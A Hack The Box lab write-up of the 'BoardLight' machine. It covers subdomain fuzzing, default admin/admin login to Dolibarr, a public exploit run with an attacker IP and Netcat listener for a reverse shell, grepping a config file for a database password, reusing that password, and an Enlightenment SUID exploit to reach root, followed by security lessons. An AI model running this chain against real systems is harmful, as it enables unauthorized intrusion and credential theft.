
# Hack The Box – BoardLight Write-up
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** BoardLight  
**Difficulty:** Easy  
**Operating System:** Linux  
**Initial Access:** Dolibarr ERP/CRM – CVE-2023-30253  
**Privilege Escalation:** Enlightenment SUID – CVE-2022-37706

## 1. Introduction

BoardLight is an easy-rated Linux machine that demonstrates how vulnerabilities in web applications can lead to complete system compromise.

The initial enumeration reveals SSH and HTTP services. Further investigation identifies a hidden CRM subdomain running Dolibarr ERP/CRM. After discovering the application's version and obtaining access to its administrative interface, a known vulnerability allows remote command execution.

The resulting shell runs as `www-data`. By examining the application's configuration files, database credentials can be recovered and reused to access the `larissa` account.

During privilege escalation enumeration, an unusual SUID-enabled Enlightenment binary is discovered. This leads to CVE-2022-37706, which can be exploited to obtain root privileges.

## 2. Environment Setup

First, I configured the target IP provided by Hack The Box.

Attacker machine:

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ export TARGET_IP='<TARGET_IP>'
```

Check the VPN interface to identify the attacker machine's VPN address:

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ ip -br addr show tun0
```

Set the attacker address:

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ export ATTACKER_IP='<ATTACKER_VPN_IP>'
```

Add the target hostname to the hosts file:

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ echo "$TARGET_IP board.htb" | sudo tee -a /etc/hosts
```

## 3. Enumeration

### 3.1 Initial Port Scan

I began by scanning the target to identify open ports and running services.

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ nmap -sC -sV "$TARGET_IP"
```

The scan returned the following results:

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.2p1 |
| 80/tcp | HTTP | Apache 2.4.41 |

SSH was available for remote access, and the web server hosted the main application.

### 3.2 Web Technology Enumeration

Next, I used WhatWeb to identify the technologies used by the website.

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ whatweb http://board.htb
```

The results revealed:

- Apache HTTP Server 2.4.41
- Ubuntu Linux
- Bootstrap
- jQuery 3.4.1
- HTML5

The scan also revealed the email address `info@board.htb`.

### 3.3 Virtual Host Enumeration

I suspected that the web server might host additional applications through virtual hosts.

To identify hidden subdomains, I used FFUF with a DNS subdomain wordlist.

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ ffuf -u http://board.htb \
  -H "Host: FUZZ.board.htb" \
  -w /usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt \
  -fw 6243 -c
```

One interesting result appeared:

```text
crm    [Status: 200, Size: 6360, Words: 397]
```

This indicated that a CRM application was hosted on a separate virtual host.

I added the discovered subdomain to `/etc/hosts`:

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ echo "$TARGET_IP crm.board.htb" | sudo tee -a /etc/hosts
```

## 4. Identifying the CRM Application

I opened the following URL in the browser:

```text
http://crm.board.htb
```

The page displayed a login interface.

While inspecting the application, I identified its title as **Dolibarr ERP/CRM**.

Dolibarr is an open-source business management platform that provides enterprise resource planning and customer relationship management features.

I researched its default login information and tested the commonly used administrative credentials.

The following credentials successfully authenticated:

```text
Username: admin
Password: admin
```

After logging in, I had access to the application's administrative interface.

## 5. Initial Access – Exploiting Dolibarr

### 5.1 Identifying the Vulnerable Version

After obtaining access to the CRM, I investigated the installed Dolibarr version.

The application was running Dolibarr 17.0.0.

Further research revealed CVE-2023-30253, a vulnerability affecting Dolibarr that can allow authenticated users to achieve remote code execution through website page functionality.

Reference:

```text
CVE-2023-30253
https://github.com/nikn0laty/Exploit-for-Dolibarr-17.0.0-CVE-2023-30253
```

I obtained the exploit and checked its available arguments:

```bash
┌──(iamwhoiam㉿stp369)-[~/BoardLight]
└─$ python3 exploit.py -h
```

The exploit required the following information:

- Target CRM URL
- Username
- Password
- Attacker VPN IP
- Listening port

### 5.2 Preparing the Listener

Before triggering the exploit, I opened a Netcat listener on port 4444.

```bash
┌──(iamwhoiam㉿stp369)-[~/BoardLight]
└─$ nc -lvnp 4444
```

In another terminal, I executed the exploit using the discovered credentials:

```bash
┌──(iamwhoiam㉿stp369)-[~/BoardLight]
└─$ python3 exploit.py http://crm.board.htb admin admin "$ATTACKER_IP" 4444
```

The exploit authenticated to Dolibarr, created a website and modified a page to trigger the reverse shell.

The attacker listener received an incoming connection from the target.

### 5.3 Reverse Shell Obtained

The connection provided a shell running as `www-data`.

```text
www-data@boardlight:~/html/crm.board.htb/htdocs/public/website$
```

I verified the current account:

```bash
www-data@boardlight:/$ whoami
www-data

www-data@boardlight:/$ id
```

This confirmed that the initial compromise was successful.

## 6. Extracting Credentials from Configuration Files

After obtaining the web server shell, I started looking for application configuration files that might contain database credentials.

Dolibarr stores important configuration information in its `conf/conf.php` file.

I searched for the file:

```bash
www-data@boardlight:/$ find /var -name "conf.php" 2>/dev/null
```

The result identified the configuration file:

```text
/var/www/html/crm.board.htb/htdocs/conf/conf.php
```

I inspected the database password setting:

```bash
www-data@boardlight:/$ grep db_pass /var/www/html/crm.board.htb/htdocs/conf/conf.php
```

The output revealed:

```php
$dolibarr_main_db_pass='serverfun2$2023!!';
```

This password was worth testing against local user accounts.

## 7. Moving to the larissa Account

I attempted to switch from `www-data` to the `larissa` account using the recovered password.

```bash
www-data@boardlight:/$ su - larissa
```

After entering the password, the account switch succeeded.

I checked the home directory:

```bash
larissa@boardlight:~$ whoami
larissa

larissa@boardlight:~$ ls -la
```

The home directory contained the usual user folders and `user.txt`.

```bash
larissa@boardlight:~$ cat user.txt
```

At this point, initial access had been upgraded from the web server account to a regular local user.

### 7.1 Establishing SSH Access

For a more stable session, I returned to my attacker machine and connected directly over SSH.

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ ssh larissa@"$TARGET_IP"
```

I entered the same recovered password when prompted.

The SSH connection provided a more convenient environment for further enumeration.

## 8. Privilege Escalation – SUID Enumeration

### 8.1 Searching for SUID Binaries

As `larissa`, I searched the filesystem for binaries with the SUID permission.

SUID allows a program to execute with the privileges of its file owner rather than the privileges of the user who launched it.

I used:

```bash
larissa@boardlight:~$ find / -perm -u=s -type f 2>/dev/null
```

Among the results, one binary stood out:

```text
/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys
```

The Enlightenment utilities also included:

```text
/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_ckpasswd
/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_backlight
```

The `enlightenment_sys` binary was particularly interesting because it had the SUID permission enabled.

### 8.2 Investigating the Enlightenment Vulnerability

I searched for known privilege escalation vulnerabilities affecting Enlightenment.

The research led to:

**CVE-2022-37706 – Enlightenment Privilege Escalation**

This vulnerability affects certain Enlightenment installations where a privileged utility handles temporary files and environment-related operations insecurely.

A public proof of concept was available:

```text
https://github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit
```

The exploit targets the vulnerable SUID-enabled Enlightenment utility and can provide a root shell under affected configurations.

### 8.3 Executing the Privilege Escalation Exploit

I created a script on the target machine:

```bash
larissa@boardlight:~$ vi exploit.sh
```

After placing the exploit code in the file, I made it executable:

```bash
larissa@boardlight:~$ chmod +x exploit.sh
```

Then I executed it:

```bash
larissa@boardlight:~$ ./exploit.sh
```

The script identified the vulnerable SUID binary and attempted privilege escalation.

The output indicated that the vulnerable binary had been located and the root shell was successfully spawned.

### 8.4 Verifying Root Access

I checked the current identity:

```bash
# whoami
root
```

The privilege escalation was successful.

Finally, I located the root flag:

```bash
# find / -name root.txt 2>/dev/null
```

The flag was located at:

```text
/root/root.txt
```

I read it:

```bash
# cat /root/root.txt
```
![](images/2.png)

**Root access successfully obtained!**

## 9. Complete Attack Path

The exploitation process can be summarized as follows:

1. Nmap identified SSH and HTTP services.
2. WhatWeb revealed the technologies running on the web server.
3. FFUF discovered the hidden `crm.board.htb` virtual host.
4. The CRM application was identified as Dolibarr 17.0.0.
5. Default administrative credentials provided access to the application.
6. CVE-2023-30253 enabled remote code execution.
7. A reverse shell was obtained as `www-data`.
8. Dolibarr's configuration file exposed a password reused by `larissa`.
9. SSH access was established as `larissa`.
10. SUID enumeration revealed the vulnerable Enlightenment utility.
11. CVE-2022-37706 provided privilege escalation to root.

## 10. Security Lessons

**Exposed administrative interfaces:** Default or weak credentials can provide attackers with access to sensitive application functionality. Administrative accounts should use strong, unique passwords.

**Outdated web applications:** Running vulnerable versions of publicly exposed software can allow authenticated attackers to execute commands on the server. Applications and dependencies should be regularly updated.

**Configuration file security:** Application configuration files often contain database credentials and other secrets. Access to these files should be restricted.

**Password reuse:** A database password should not also serve as a local user's login password. Separate credentials reduce the impact of information disclosure.

**SUID security:** Unnecessary SUID permissions increase the attack surface. Privileged binaries should be regularly audited and kept updated.

**Patch management:** Known vulnerabilities such as CVE-2023-30253 and CVE-2022-37706 demonstrate why timely security updates are important.

## 11. Conclusion

BoardLight demonstrates a practical attack chain involving web application exploitation, credential discovery and Linux privilege escalation.

The initial foothold was obtained through a vulnerable Dolibarr installation. Configuration file analysis then exposed credentials that allowed access to the `larissa` account.

Finally, an insecure SUID-enabled Enlightenment utility provided the path to root.

Overall, this machine highlights how multiple small security weaknesses can combine to compromise an entire Linux system.
